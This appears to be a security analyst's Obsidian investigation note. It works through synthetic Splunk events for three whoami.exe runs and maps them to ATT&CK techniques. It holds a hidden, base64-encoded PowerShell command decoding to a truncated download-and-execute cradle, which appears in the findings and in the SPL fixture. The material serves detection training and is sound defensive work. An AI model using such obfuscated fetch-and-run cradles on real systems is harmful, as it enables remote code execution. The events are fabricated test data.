---
date: 2026-07-19
type: investigation
status: reviewed
severity: medium
data-source: synthetic-test-data
tags:
  - siem-investigation
  - synthetic-test-data
  - attack/t1033
  - attack/t1059.001
  - attack/t1027
  - attack/t1105
  - host/win10-corp-042
  - host/srv-file-07
  - user/jsmith
  - user/svc_backup
techniques:
  - T1033
  - T1059.001
  - T1027
  - T1105
related:
  - "[[2026-07-19-splunk-whoami]]"
  - "[[2026-07-19-whoami]]"
---

# Frontmatter
---
date: 2026-07-19
tags: [siem-investigation, synthetic-test-data, attack/t1033, attack/t1059.001, attack/t1027, attack/t1105, host/win10-corp-042, host/srv-file-07, user/jsmith, user/svc_backup]
techniques: [T1033, T1059.001, T1027, T1105]
---

# Backlinks
[[T1033]] links to technique note
[[T1059.001]] links to technique note
[[T1027]] links to technique note
[[T1105]] links to technique note
[[2026-07-19-splunk-whoami]] links to related investigation
[[2026-07-19-whoami]] links to related investigation

# Investigation: splunk-whoami (Enriched)

> [!warning] Synthetic test data
> This note is an enriched rebuild of [[2026-07-19-splunk-whoami]], generated to demonstrate a fully-featured Obsidian investigation note. The underlying events come from a `makeresults`-based query (`queries/secondwhoami.spl`) that **fabricates** `whoami.exe` process-creation events — nothing here reflects a real detection or real indexed Sysmon data. Do not action this as a live incident.

## Summary

Three `whoami.exe` executions were synthesized against a 24-hour window. Two are unremarkable discovery activity launched from `cmd.exe`. The third — `whoami /priv` on host [[WIN10-CORP-042]] under user [[jsmith]] — was spawned by a hidden, no-profile PowerShell process running a base64-encoded (`-enc`) command that decodes to a `WebClient.DownloadString` cradle, immediately followed by a privilege check. That sequence (obfuscated download cradle → privilege enumeration) is a textbook post-exploitation pattern.

## Timeline

| Time (Eastern) | Host | User | Command | Verdict |
|---|---|---|---|---|
| 2026-07-19 12:25:58 | [[SRV-FILE-07]] | [[svc_backup]] | `whoami /groups` (parent: `cmd.exe /c whoami /groups`) | 🟢 Benign |
| 2026-07-19 13:25:58 | [[WIN10-CORP-042]] | [[jsmith]] | `whoami /all` (parent: `cmd.exe /c whoami /all`) | 🟢 Benign |
| 2026-07-19 14:40:58 | [[WIN10-CORP-042]] | [[jsmith]] | `whoami /priv` (parent: `powershell.exe -nop -w hidden -enc …`) | 🔴 Suspicious |

## Findings

> [!success] Benign — routine discovery
> `svc_backup@SRV-FILE-07` ran `whoami /groups` via `cmd.exe`. Standard shell parentage, no obfuscation, consistent with a scheduled backup job checking its own group membership. — [[T1033]]

> [!success] Benign — routine discovery
> `jsmith@WIN10-CORP-042` ran `whoami /all` via `cmd.exe`. Common IT/helpdesk troubleshooting pattern. — [[T1033]]

> [!danger] Suspicious — obfuscated download cradle followed by privilege check
> `jsmith@WIN10-CORP-042`: `powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAA=`
>
> Decoded (UTF-16LE, `base64 -d | iconv -f UTF-16LE -t UTF-8`):
> ```powershell
> IEX (New-Object Net.WebClient).DownloadString(
> ```
> - `-nop -w hidden` suppresses the profile and hides the console window — evasive execution. — [[T1059.001]]
> - `-enc` (base64) obfuscates the actual command from casual log review. — [[T1027]]
> - `Net.WebClient).DownloadString(` is a classic fileless download cradle, staging remote content for in-memory execution. — [[T1105]]
> - The immediately following `whoami /priv` under the same parent lineage is consistent with an attacker/implant enumerating its privilege level right after payload staging. — [[T1033]]

## MITRE ATT&CK Mapping

| Technique | Name | Tactic | Evidence |
|---|---|---|---|
| [[T1033]] | System Owner/User Discovery | Discovery | All three `whoami` invocations; most notable when paired with the encoded PowerShell parent |
| [[T1059.001]] | Command and Scripting Interpreter: PowerShell | Execution | Hidden, no-profile `powershell.exe -enc` parent process |
| [[T1027]] | Obfuscated Files or Information | Defense Evasion | Base64-encoded (`-enc`) PowerShell command line |
| [[T1105]] | Ingress Tool Transfer | Command and Control | Decoded payload references `Net.WebClient.DownloadString` |

## Query

- **Source file:** `queries/secondwhoami.spl`
- **Timerange:** `-24h to now`
- **Result count:** `3`

```spl
| makeresults count=3
| streamstats count as row
| eval _time = case(
    row=1, relative_time(now(), "-2h"),
    row=2, relative_time(now(), "-45m"),
    row=3, relative_time(now(), "-3h")
  )
| eval host = case(
    row=1, "WIN10-CORP-042",
    row=2, "WIN10-CORP-042",
    row=3, "SRV-FILE-07"
  )
| eval User = case(
    row=1, "CORP\\jsmith",
    row=2, "CORP\\jsmith",
    row=3, "CORP\\svc_backup"
  )
| eval EventCode = 1
| eval Image = "C:\\Windows\\System32\\whoami.exe"
| eval CommandLine = case(
    row=1, "whoami /all",
    row=2, "whoami /priv",
    row=3, "whoami /groups"
  )
| eval ParentImage = case(
    row=1, "C:\\Windows\\System32\\cmd.exe",
    row=2, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    row=3, "C:\\Windows\\System32\\cmd.exe"
  )
| eval ParentCommandLine = case(
    row=1, "cmd.exe /c whoami /all",
    row=2, "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAA=",
    row=3, "cmd.exe /c whoami /groups"
  )
| eval index = "sysmon"
| table _time, index, host, User, EventCode, Image, CommandLine, ParentImage, ParentCommandLine
| sort _time
```

## Related Notes

- [[2026-07-19-splunk-whoami]] — the un-enriched version of this same synthetic run
- [[2026-07-19-whoami]] — earlier real (non-synthetic) query against `index=sysmon`, zero results

## Recommended Actions

- [ ] If this were real: pull the full `-enc` blob (this one is truncated by design) and decode the complete command
- [ ] Correlate `jsmith`'s PowerShell process with EDR/AMSI telemetry for the same timeframe
- [ ] Confirm whether `svc_backup`'s `whoami /groups` matches an expected scheduled task definition
- [ ] If reused as a real detection, replace the `makeresults` fixture with a genuine `index=sysmon` search (see [[2026-07-19-splunk-whoami]] for context on why this file currently generates synthetic data)

## Analyst Notes

*(left blank for human review)*
